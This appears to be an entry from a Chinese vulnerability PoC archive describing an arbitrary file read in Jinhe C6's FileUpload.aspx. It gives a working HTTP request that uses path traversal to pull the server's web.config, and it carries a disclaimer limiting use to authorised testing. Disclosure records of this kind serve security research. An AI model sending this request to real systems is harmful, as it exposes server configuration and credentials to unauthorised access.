---
title: 金和C6 FileUpload.aspx 存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 金和
product: 金和C6
published: '2025-07-26'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9762.html
biupoc_url: https://poc.biu.life/ti/7IDiYRV0Q7hkF5LUAagn0-VLtiMCrYp2HPtn1ZLqfnC5qjdXzz0sD6DFZOXcYPdAu1Q88HcGiVO7brOiIy9awBB5vkEQT0hFtRI8OWqMLc6T5Q
references:
- https://czopto.clicksun.com.cn/mis/bbs/showapp.asp?id=32787
- https://47.114.112.33/DVB-2025-9762.html
- https://www.wlaqsys.com/archives/11802
- https://cn-sec.com/archives/4303051.html
- https://www.ddpoc.com/DVB-2025-9762.html
- https://www.wlaqsys.com/archives/category/web1/%E9%87%91%E5%92%8Coa
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8DOAC6-FileDownLoad.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# 金和C6 FileUpload.aspx 存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7IDiYRV0Q7hkF5LUAagn0-VLtiMCrYp2HPtn1ZLqfnC5qjdXzz0sD6DFZOXcYPdAu1Q88HcGiVO7brOiIy9awBB5vkEQT0hFtRI8OWqMLc6T5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：金和C6
- **收录日期**：2025-07-26
- **PoC 状态**：Public

## 描述

金和C6 FileUpload.aspx 存在文件读取漏洞，利用此漏洞可获取服务器敏感信息。

## PoC

```http
POST /c6/JHSoft.WCF/FunctionNew/FileUpload.aspx/ HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

filename=../../../c6/web.config
```

独立文件：[`pocs/2025/2025_金和c6-fileupload-aspx-存在任意文件读取漏洞.http`](../../pocs/2025/2025_金和c6-fileupload-aspx-存在任意文件读取漏洞.http)


## 参考链接

- https://czopto.clicksun.com.cn/mis/bbs/showapp.asp?id=32787
- https://47.114.112.33/DVB-2025-9762.html
- https://www.wlaqsys.com/archives/11802
- https://cn-sec.com/archives/4303051.html
- https://www.ddpoc.com/DVB-2025-9762.html
- https://www.wlaqsys.com/archives/category/web1/%E9%87%91%E5%92%8Coa
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8DOAC6-FileDownLoad.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
